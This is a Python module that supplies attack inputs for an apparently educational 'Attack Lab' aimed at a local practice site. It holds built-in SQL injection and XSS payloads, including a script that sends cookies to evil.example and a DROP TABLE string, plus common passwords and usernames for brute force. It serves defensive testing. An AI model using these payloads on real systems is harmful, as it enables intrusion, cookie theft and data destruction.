"""
What the Attack Lab sends.

SQL injection and XSS strings come from PayloadsAllTheThings: the HARD-SET source, which the AI
never trained on, so the lab is a fair test. They are read from data/raw/ (downloaded and SHA-256
checked by train-model.bat). Before that has run, a small built-in list is used instead.
Passwords for brute force are a short list of very common passwords; the practice site's real
admin password is in it, so a long enough attack "succeeds", as it would on a real weak site.
"""

import json
import random
from functools import lru_cache

from app.ml.dataset import RAW_DIR, SOURCES_FILE, clean_lines, dedupe, sha256_bytes

BUILT_IN = {
    "sqli": ["' OR '1'='1", "' OR 1=1--", "admin'--", "' UNION SELECT username, password FROM users--",
             "1' AND SLEEP(5)--", "' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)--",
             "') OR ('1'='1", "1; DROP TABLE users", "' UNION SELECT NULL, NULL--", "%27%20OR%201=1--"],
    "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>", "<svg onload=alert(1)>",
            "<a href=\"javascript:alert(1)\">win a prize</a>", "<body onload=alert('xss')>",
            "\"><script>fetch('//evil.example/?c='+document.cookie)</script>", "<iframe src=javascript:alert(1)>",
            "<details open ontoggle=alert(1)>"],
}
PASSWORDS = ["123456", "password", "123456789", "12345678", "qwerty", "abc123", "111111", "letmein", "welcome",
             "admin", "iloveyou", "monkey", "dragon", "football", "baseball", "master", "shadow", "superman",
             "trustno1", "hello123", "freedom", "whatever", "qazwsx", "michael", "ninja", "mustang", "password1",
             "admin123", "root", "toor", "passw0rd", "Summer2024!", "Welcome@1", "india123", "pune2026",
             "cricket", "sachin10", "qwerty123", "zaq12wsx", "sunshine", "sunshine1", "princess", "starwars",
             "login", "changeme", "default", "secret", "access", "flower", "hottie"]
USERNAMES = ["admin", "neha", "ravi", "priya", "root", "test", "guest", "support", "info", "user", "sales",
             "manager", "demo", "operator", "web"]


@lru_cache(maxsize=1)
def library() -> dict[str, list[str]]:
    """{'sqli': [...], 'xss': [...], 'source': 'PayloadsAllTheThings (...)' or 'built-in list'}"""
    try:
        sources = json.loads(SOURCES_FILE.read_text(encoding="utf-8"))["sources"]
    except (OSError, ValueError):
        sources = []
    found: dict[str, list[str]] = {"sqli": [], "xss": []}
    for item in sources:
        if item["role"] != "hard" or item["label"] not in found:
            continue
        path = RAW_DIR / item["file"]
        try:
            data = path.read_bytes()
        except OSError:
            continue
        if sha256_bytes(data) != item["sha256"]:
            continue  # changed on disk: never use it
        found[item["label"]].extend(clean_lines(data.decode("utf-8", errors="replace")))
    if found["sqli"] and found["xss"]:
        return {"sqli": dedupe(found["sqli"]), "xss": dedupe(found["xss"]),
                "source": "PayloadsAllTheThings (pinned, SHA-256 checked; never used to train the AI)"}
    return {**BUILT_IN, "source": "built-in list (run train-model.bat to use PayloadsAllTheThings)"}


def picker(kind: str, seed: int) -> random.Random:
    return random.Random(f"{kind}:{seed}")
